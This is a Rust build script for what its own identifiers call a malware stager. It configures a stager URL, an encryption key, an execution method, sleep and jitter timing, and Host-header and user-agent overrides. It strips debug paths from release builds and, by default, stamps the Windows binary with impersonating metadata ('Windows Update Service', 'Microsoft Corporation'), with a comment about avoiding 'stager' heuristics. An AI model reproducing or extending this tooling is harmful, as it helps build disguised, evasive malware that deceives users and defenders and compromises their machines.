fn main() {
    // Re-run if stager config env vars change
    println!("cargo:rerun-if-env-changed=STAGER_URL");
    println!("cargo:rerun-if-env-changed=STAGER_KEY");
    println!("cargo:rerun-if-env-changed=STAGER_EXEC_METHOD");
    println!("cargo:rerun-if-env-changed=STAGER_SLEEP_SECS");
    println!("cargo:rerun-if-env-changed=STAGER_JITTER_SECS");
    println!("cargo:rerun-if-env-changed=STAGER_HOST_HEADER");
    println!("cargo:rerun-if-env-changed=STAGER_USER_AGENT");

    if std::env::var("STAGER_DEBUG").unwrap_or_default() == "1" {
        println!("cargo:rustc-cfg=stager_debug");
    }

    // Parse STAGER_KEY and write to OUT_DIR
    let key_str = std::env::var("STAGER_KEY").unwrap_or_else(|_| "0000000000000000000000000000000000000000000000000000000000000000".to_string());
    
    // First, try to treat it as a raw 32-byte string if it's exactly 32 characters
    let key_bytes = if key_str.len() == 32 {
        key_str.into_bytes()
    } else if let Ok(bytes) = hex::decode(&key_str) {
        bytes
    } else if let Ok(bytes) = base64::Engine::decode(&base64::engine::general_purpose::STANDARD, &key_str) {
        bytes
    } else {
        key_str.into_bytes()
    };

    if key_bytes.len() != 32 {
        panic!("STAGER_KEY must decode to exactly 32 bytes (got {} bytes)", key_bytes.len());
    }

    let out_dir = std::env::var("OUT_DIR").unwrap();
    let dest_path = std::path::Path::new(&out_dir).join("key.rs");
    
    let mut formatted_key = String::new();
    for (i, b) in key_bytes.iter().enumerate() {
        formatted_key.push_str(&format!("0x{:02x}, ", b));
        if (i + 1) % 8 == 0 {
            formatted_key.push('\n');
        }
    }

    let code = format!(
        "pub static PAYLOAD_KEY: [u8; 32] = [\n{}];\n",
        formatted_key
    );

    std::fs::write(&dest_path, code).unwrap();

    // Prevent PDB path leaks in release builds
    if std::env::var("PROFILE").unwrap_or_default() == "release" {
        println!("cargo:rustc-link-arg=/DEBUG:NONE");
        println!("cargo:rustc-link-arg=/EMITPDB:NO");
    }

    // PE metadata — Windows only
    #[cfg(target_os = "windows")]
    {
        println!("cargo:rerun-if-env-changed=PE_FILE_DESCRIPTION");
        println!("cargo:rerun-if-env-changed=PE_PRODUCT_NAME");
        println!("cargo:rerun-if-env-changed=PE_COMPANY_NAME");
        println!("cargo:rerun-if-env-changed=PE_FILE_VERSION");
        println!("cargo:rerun-if-env-changed=PE_ICON_PATH");

        let mut res = winresource::WindowsResource::new();

        // Avoid Windows UAC elevation heuristics triggering on the word "stager"
        res.set_manifest(r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<assembly xmlns="urn:schemas-microsoft-com:asm.v1" manifestVersion="1.0">
  <trustInfo xmlns="urn:schemas-microsoft-com:asm.v3">
    <security>
      <requestedPrivileges>
        <requestedExecutionLevel level="asInvoker" uiAccess="false"/>
      </requestedPrivileges>
    </security>
  </trustInfo>
</assembly>
"#);

        if let Ok(desc) = std::env::var("PE_FILE_DESCRIPTION") {
            res.set("FileDescription", &desc);
        } else {
            res.set("FileDescription", "Windows Update Service");
        }

        if let Ok(name) = std::env::var("PE_PRODUCT_NAME") {
            res.set("ProductName", &name);
        } else {
            res.set("ProductName", "Microsoft Windows");
        }

        if let Ok(company) = std::env::var("PE_COMPANY_NAME") {
            res.set("CompanyName", &company);
        } else {
            res.set("CompanyName", "Microsoft Corporation");
        }

        if let Ok(version) = std::env::var("PE_FILE_VERSION") {
            res.set("FileVersion", &version);
        } else {
            res.set("FileVersion", "10.0.0.0");
        }

        if let Ok(icon_path) = std::env::var("PE_ICON_PATH")
            && std::path::Path::new(&icon_path).exists()
        {
            res.set_icon(&icon_path);
        }

        if let Err(e) = res.compile() {
            eprintln!("cargo:warning=Failed to compile Windows resources: {e}");
        }
    }
}
